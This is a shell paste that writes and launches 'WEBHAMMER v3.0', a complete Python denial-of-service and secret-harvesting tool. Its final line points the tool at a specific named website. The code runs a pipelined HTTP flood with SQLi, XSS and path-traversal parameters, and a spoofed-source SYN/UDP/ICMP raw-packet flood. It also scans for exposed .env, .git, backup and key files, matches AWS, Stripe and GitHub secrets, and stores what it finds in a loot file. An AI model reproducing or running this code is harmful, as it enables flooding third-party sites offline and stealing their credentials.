cat > ~/webhammer.py <<'PASTE_END'
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WEBHAMMER v3.0 — Termux / Linux ready, ZERO dependency (stdlib only)
· HTTP flood   250 request/round, pipelined keep-alive, មិនឈប់
· Packet flood 250 packet/round (raw SYN/UDP/ICMP បើ root, បើអត់ → UDP)
· Hunter       .env / .git / backup / SQL / secret leak  ->  loot.txt
· Loop         24h, ឈប់ដោយ Ctrl+C
"""
import asyncio, os, random, re, signal, socket, ssl, struct, sys, threading, time

OK, ER, WR, IN, BD, X = "\033[92m", "\033[91m", "\033[93m", "\033[96m", "\033[1m", "\033[0m"

UAS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
       "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
       "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.4 Safari/605.1.15",
       "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1"]
PATHS = ["/", "/index.php", "/index.html", "/?id=1", "/?s=", "/api/", "/login", "/search?q=test",
         "/robots.txt", "/sitemap.xml", "/wp-login.php", "/?p=1", "/contact", "/about", "/favicon.ico"]
KEYS = ["id", "page", "q", "s", "lang", "cat", "p", "view", "file", "url", "search", "user"]
HOT = []

SECRETS = {"AWS_KEY": r"AKIA[0-9A-Z]{16}", "GOOGLE_KEY": r"AIza[0-9A-Za-z\-_]{35}",
           "STRIPE_LIVE": r"sk_live_[0-9a-zA-Z]{24,}", "GITHUB_TOKEN": r"gh[pousr]_[0-9A-Za-z]{36}",
           "SLACK": r"xox[bapr]-[0-9A-Za-z\-]{10,}",
           "JWT": r"eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}",
           "PRIVATE_KEY": r"-----BEGIN [A-Z ]*PRIVATE KEY-----",
           "SENDGRID": r"SG\.[A-Za-z0-9_\-]{22}\.[A-Za-z0-9_\-]{43}"}
RX = {k: re.compile(v) for k, v in SECRETS.items()}
ENV_RX = re.compile(r"(?m)^\s*[A-Z][A-Z0-9_]{2,}\s*=\s*\S")

ENV_PATHS = ["/.env", "/.env.local", "/.env.production", "/.env.prod", "/.env.dev", "/.env.development",
  "/.env.staging", "/.env.test", "/.env.save", "/.env.old", "/.env.bak", "/.env.backup", "/.env.example",
  "/.env.dist", "/.env.vault", "/.env.production.local", "/.env.db", "/.env.mysql", "/.envrc", "/.flaskenv",
  "/app/.env", "/api/.env", "/src/.env", "/config/.env", "/backend/.env", "/laravel/.env", "/public/.env",
  "/html/.env", "/www/.env", "/dev/.env", "/prod/.env", "/admin/.env", "/server/.env", "/env",
  "/.git/config", "/.git/HEAD", "/.git/index", "/.svn/entries", "/.DS_Store", "/.htaccess", "/.htpasswd",
  "/wp-config.php", "/wp-config.php.bak", "/wp-config.php~", "/config.php.bak", "/config.json", "/config.yml",
  "/settings.py", "/application.properties", "/composer.json", "/package.json", "/Dockerfile",
  "/docker-compose.yml", "/backup.sql", "/backup.zip", "/backup.tar.gz", "/db.sql", "/database.sql",
  "/dump.sql", "/data.sql", "/www.zip", "/site.zip", "/source.zip", "/phpinfo.php", "/info.php",
  "/server-status", "/error_log", "/error.log", "/debug.log", "/storage/logs/laravel.log",
  "/actuator/env", "/actuator/health", "/actuator/heapdump", "/swagger.json", "/v2/api-docs",
  "/credentials.json", "/id_rsa", "/.ssh/id_rsa", "/.idea/workspace.xml", "/.well-known/security.txt"]

class St:
    def __init__(self):
        self.lock = threading.Lock()
        self.req = self.rerr = self.pkt = self.perr = self.find = self.bytes = 0
        self.t0 = time.time()
        self.stop = threading.Event()
    def add(self, **kw):
        with self.lock:
            for k, v in kw.items():
                setattr(self, k, getattr(self, k) + v)
S = St()

def rand_ip():
    return "%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255),
                            random.randint(0, 255), random.randint(1, 254))

def rnd_val():
    return random.choice([str(random.randint(1, 999999)),
                          "".join(random.choices("abcdefghijklmnopqrstuvwxyz", k=8)),
                          "%27%3Cscript%3E", "1%27+OR+1%3D1--", "../../../../etc/passwd"])

# ── HTTP flood (raw pipelined keep-alive) ─────────────────────
def build_requests(host_header, batch):
    buf = []
    for _ in range(batch):
        path = random.choice(HOT) if (HOT and random.random() < 0.6) else random.choice(PATHS)
        if random.random() < 0.75:
            path += ("&" if "?" in path else "?") + random.choice(KEYS) + "=" + rnd_val()
        buf.append(f"GET {path} HTTP/1.1\r\nHost: {host_header}\r\nUser-Agent: {random.choice(UAS)}\r\n"
                   f"Accept: */*\r\nAccept-Encoding: identity\r\nConnection: keep-alive\r\n"
                   f"Cache-Control: no-cache\r\nPragma: no-cache\r\n"
                   f"X-Forwarded-For: {rand_ip()}\r\nX-Real-IP: {rand_ip()}\r\n\r\n")
    return "".join(buf).encode()

def make_ctx(use_ssl):
    if not use_ssl:
        return None
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx

async def http_worker(host, port, host_header, use_ssl, batch):
    ctx = make_ctx(use_ssl)
    while not S.stop.is_set():
        w = None
        try:
            r, w = await asyncio.open_connection(host, port, ssl=ctx, limit=1 << 20)
            while not S.stop.is_set():
                payload = build_requests(host_header, batch)
                w.write(payload)
                await w.drain()
                S.add(req=batch, bytes=len(payload))
                for _ in range(6):
                    try:
                        chunk = await asyncio.wait_for(r.read(65536), 0.02)
                        if not chunk:
                            raise ConnectionError
                    except asyncio.TimeoutError:
                        break
                    except Exception:
                        raise
        except Exception:
            S.add(rerr=batch)
            await asyncio.sleep(0.05)
        finally:
            if w is not None:
                try: w.close()
                except Exception: pass

# ── packet flood ──────────────────────────────────────────────
def cksum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    s = (s >> 16) + (s & 0xFFFF); s += s >> 16
    return ~s & 0xFFFF

def ip_hdr(src, dst, proto, plen):
    h = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + plen, random.randint(0, 65535), 0,
                    64, proto, 0, socket.inet_aton(src), socket.inet_aton(dst))
    return h[:10] + struct.pack("!H", cksum(h)) + h[12:]

def build_udp(src, dst, port):
    pl = os.urandom(random.randint(8, 1200)); sp = random.randint(1024, 65535); ln = 8 + len(pl)
    u = struct.pack("!HHHH", sp, port, ln, 0) + pl
    ps = socket.inet_aton(src) + socket.inet_aton(dst) + struct.pack("!BBH", 0, 17, ln)
    c = cksum(ps + u) or 0xFFFF
    return ip_hdr(src, dst, 17, ln) + struct.pack("!HHHH", sp, port, ln, c) + pl

def build_syn(src, dst, port):
    sp = random.randint(1024, 65535); seq = random.randint(0, 2**32 - 1)
    t = struct.pack("!HHLLBBHHH", sp, port, seq, 0, 0x50, 0x02, 64240, 0, 0)
    ps = socket.inet_aton(src) + socket.inet_aton(dst) + struct.pack("!BBH", 0, 6, len(t))
    t = t[:16] + struct.pack("!H", cksum(ps + t)) + t[18:]
    return ip_hdr(src, dst, 6, len(t)) + t

def build_icmp(src, dst):
    pl = os.urandom(random.randint(16, 512))
    h = struct.pack("!BBHHH", 8, 0, 0, 1, 1)
    i = struct.pack("!BBHHH", 8, 0, cksum(h + pl), 1, 1) + pl
    return ip_hdr(src, dst, 1, len(i)) + i

def packet_flood(host, port, batch, spoof=True):
    try:
        dst = socket.gethostbyname(host)
    except Exception as e:
        print(f"{ER}[PKT] DNS fail: {e}{X}"); return
    me = "127.0.0.1"
    try:
        s0 = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s0.connect(("8.8.8.8", 80)); me = s0.getsockname()[0]; s0.close()
    except Exception:
        pass
    raw = True
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    except Exception:
        raw = False
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        print(f"{WR}[PKT] គ្មាន root → UDP-only mode{X}")
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 << 20)
    except Exception:
        pass
    print(f"{OK}[PKT] {dst}:{port} raw={raw} batch={batch}{X}")
    while not S.stop.is_set():
        for _ in range(batch):
            if S.stop.is_set():
                break
            try:
                if raw:
                    src = rand_ip() if spoof else me
                    k = random.choice(("udp", "syn", "icmp"))
                    pkt = build_udp(src, dst, port) if k == "udp" else (
                          build_syn(src, dst, port) if k == "syn" else build_icmp(src, dst))
                    sock.sendto(pkt, (dst, 0))
                else:
                    sock.sendto(os.urandom(random.randint(16, 1200)), (dst, port))
                S.add(pkt=1)
            except Exception:
                S.add(perr=1)

# ── hunter ────────────────────────────────────────────────────
def dechunk(b):
    out = b""
    while True:
        i = b.find(b"\r\n")
        if i < 0:
            break
        try:
            size = int(b[:i].split(b";")[0], 16)
        except Exception:
            break
        if size == 0:
            break
        out += b[i + 2:i + 2 + size]
        b = b[i + 2 + size + 2:]
    return out

async def fetch(host, port, host_header, use_ssl, path, timeout=8):
    ctx = make_ctx(use_ssl)
    r, w = await asyncio.wait_for(asyncio.open_connection(host, port, ssl=ctx, limit=1 << 20), timeout)
    try:
        w.write(f"GET {path} HTTP/1.1\r\nHost: {host_header}\r\nUser-Agent: {random.choice(UAS)}\r\n"
                f"Accept: */*\r\nAccept-Encoding: identity\r\nConnection: close\r\n\r\n".encode())
        await w.drain()
        data = await asyncio.wait_for(r.read(200000), timeout)
    finally:
        try: w.close()
        except Exception: pass
    head, _, body = data.partition(b"\r\n\r\n")
    hl = head.decode("latin-1", "ignore")
    m = re.match(r"HTTP/\d\.\d\s+(\d+)", hl)
    status = int(m.group(1)) if m else 0
    if "chunked" in hl.lower():
        body = dechunk(body)
    return status, body.decode("utf-8", "ignore")

def loot(path, status, body, why):
    try:
        with open("loot.txt", "a", encoding="utf-8") as f:
            f.write(f"\n[{time.strftime('%F %T')}] {status} {path} -> {why}\n{'='*60}\n{body[:1500]}\n")
    except Exception:
        pass

async def probe(host, port, hh, use_ssl, sem, path):
    for v in (path, "//" + path.lstrip("/"), "/." + path.lstrip("/"), path + "%20"):
        if S.stop.is_set():
            return
        async with sem:
            try:
                status, body = await fetch(host, port, hh, use_ssl, v)
            except Exception:
                continue
            if status == 404 or not body:
                continue
            low = body.lower(); why = []
            if ".env" in v and len(ENV_RX.findall(body)) >= 2 and "<html" not in low[:300]:
                why.append("DOTENV")
            for name, rx in RX.items():
                if rx.search(body):
                    why.append(name)
            if any(x in low for x in ("create table", "insert into", "mysqldump")):
                why.append("SQL_DUMP")
            if "<?php" in body or "root:x:0:0" in low:
                why.append("SOURCE")
            if why:
                S.add(find=1)
                print(f"\n{OK}[FOUND]{X} {BD}{hh}{v}{X} [{status}] {WR}{','.join(why)}{X}")
                print(f"        {body[:200].replace(chr(10), ' | ')}")
                loot(hh + v, status, body, ",".join(why))
            if status in (200, 401, 403) and v not in HOT:
                HOT.append(v)
            return

async def hunt(host, port, hh, use_ssl):
    sem = asyncio.Semaphore(8)
    print(f"{IN}[HUNT] {len(ENV_PATHS)} paths -> {hh}{X}")
    await asyncio.gather(*[probe(host, port, hh, use_ssl, sem, p) for p in ENV_PATHS],
                         return_exceptions=True)

# ── main ──────────────────────────────────────────────────────
def arg(name, default=None):
    a = sys.argv[1:]
    if name in a:
        try: return a[a.index(name) + 1]
        except IndexError: return default
    return default

async def main():
    print(f"""{IN}{BD}
  ╔════════════════════════════════════════════╗
  ║  W E B H A M M E R  v3.0  (zero-dependency) ║
  ║  250 REQ/round + 250 PKT/round + .ENV HUNT  ║
  ╚════════════════════════════════════════════╝{X}""")
    url = arg("-u") or arg("--url")
    if not url:
        try:
            url = input(f"{OK}Target URL (https://site.com): {X}").strip()
        except (EOFError, KeyboardInterrupt):
            return
    if not url:
        print(f"{ER}[!] no target{X}"); return
    if "://" not in url:
        url = "https://" + url
    base = url.rstrip("/")
    host = base.split("//")[-1].split("/")[0].split(":")[0]
    use_ssl = base.startswith("https")
    port = int(arg("--port", 443 if use_ssl else 80))
    hh = host if port in (80, 443) else f"{host}:{port}"
    dur = int(arg("--duration", 86400))
    b_req = int(arg("--batch", 250))
    b_pkt = int(arg("--pkt-batch", 250))
    workers = int(arg("--workers", 2))

    for sg in (signal.SIGINT, signal.SIGTERM):
        try: asyncio.get_running_loop().add_signal_handler(sg, S.stop.set)
        except Exception: pass

    print(f"{OK}[+] target : {base}{X}")
    print(f"{OK}[+] http   : {b_req} req/round × {workers} conn{X}")
    print(f"{OK}[+] packet : {b_pkt} pkt/round port {port}{X}")
    print(f"{OK}[+] loop   : {dur}s = {dur/3600:.1f}h — Ctrl+C ឈប់{X}\n")

    if "--no-pkt" not in sys.argv:
        threading.Thread(target=packet_flood, args=(host, port, b_pkt), daemon=True).start()

    for i in range(workers):
        asyncio.create_task(http_worker(host, port, hh, use_ssl, b_req))
        await asyncio.sleep(0.15)

    end = time.time() + dur
    while not S.stop.is_set() and time.time() < end:
        await hunt(host, port, hh, use_ssl)
        for _ in range(60):
            if S.stop.is_set():
                break
            el = max(time.time() - S.t0, 0.001)
            print(f"\r{BD}[{time.strftime('%H:%M:%S')}]{X} REQ {OK}{S.req:,}{X}/{ER}{S.rerr:,}{X} "
                  f"({S.req/el:,.0f}/s) │ PKT {OK}{S.pkt:,}{X} ({S.pkt/el:,.0f}/s) │ "
                  f"FIND {WR}{S.find}{X} │ {el/3600:.2f}h  ", end="", flush=True)
            await asyncio.sleep(1)

    S.stop.set()
    el = max(time.time() - S.t0, 0.001)
    print(f"\n\n{OK}{BD}════════ FINAL ════════{X}")
    print(f"  duration : {el/3600:.2f} h")
    print(f"  requests : {S.req:,} ({S.req/el:,.0f}/s)  errors: {S.rerr:,}")
    print(f"  packets  : {S.pkt:,} ({S.pkt/el:,.0f}/s)  errors: {S.perr:,}")
    print(f"  traffic  : {S.bytes/1048576:.1f} MB")
    print(f"  findings : {S.find}  ->  {os.path.abspath('loot.txt')}")

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        S.stop.set(); print(f"\n{WR}[*] stopped{X}")
PASTE_END

python3 ~/webhammer.py -u https://nokormc.wispbyte.org | tee wh.log
